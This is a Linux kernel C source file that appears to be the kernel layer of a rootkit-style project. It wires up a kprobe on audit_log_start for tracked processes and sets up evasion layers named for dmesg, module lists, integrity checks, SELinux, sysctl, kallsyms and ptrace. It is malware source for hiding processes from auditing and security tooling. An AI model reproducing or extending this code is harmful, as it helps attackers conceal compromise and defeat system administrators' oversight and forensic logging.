// SPDX-License-Identifier: GPL-2.0
#include <linux/kernel.h>
#include "singularity_core.h"

int l3_dmesg_init(void);
void l3_dmesg_exit(void);
int l3_kmod_init(void);
void l3_kmod_exit(void);
int l3_integrity_init(void);
void l3_integrity_exit(void);
int l3_selinux_init(void);
void l3_selinux_exit(void);
int l3_sysctl_init(void);
void l3_sysctl_exit(void);
int l3_cpuinfo_install(void);
void l3_cpuinfo_uninstall(void);
int l3_version_install(void);
void l3_version_uninstall(void);
int l3_utsname_install(void);
void l3_utsname_exit(void);
int l3_kallsyms_init(void);
void l3_kallsyms_exit(void);
int l3_ptrace_filter_init(void);
void l3_ptrace_filter_exit(void);

static int audit_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid))
		sg_forensic_log(current->pid, "kaudit", "audit_suppressed", 0);
	return 0;
}

int l3_kernel_init(void)
{
	if (g_syms.audit_log_start_fn)
		sg_install_hook("l3_kaudit", SG_HOOK_KPROBE,
				"audit_log_start", audit_pre_handler, NULL);

	l3_dmesg_init();
	l3_kmod_init();
	l3_integrity_init();
	l3_selinux_init();
	l3_sysctl_init();
	l3_cpuinfo_install();
	l3_version_install();
	l3_utsname_install();
	l3_kallsyms_init();
	l3_ptrace_filter_init();
	return 0;
}

void l3_kernel_exit(void)
{
	l3_ptrace_filter_exit();
	l3_kallsyms_exit();
	l3_utsname_exit();
	l3_version_uninstall();
	l3_cpuinfo_uninstall();
	l3_sysctl_exit();
	l3_selinux_exit();
	l3_integrity_exit();
	l3_kmod_exit();
	l3_dmesg_exit();
	sg_uninstall_hook("l3_kaudit");
}

void l3_kernel_on_inject(struct sg_entry *e)
{
	if (e)
		e->layer_state |= (1U << 3);
}

void l3_kernel_on_exit(struct sg_entry *e)
{
	if (e)
		e->layer_state &= ~(1U << 3);
}
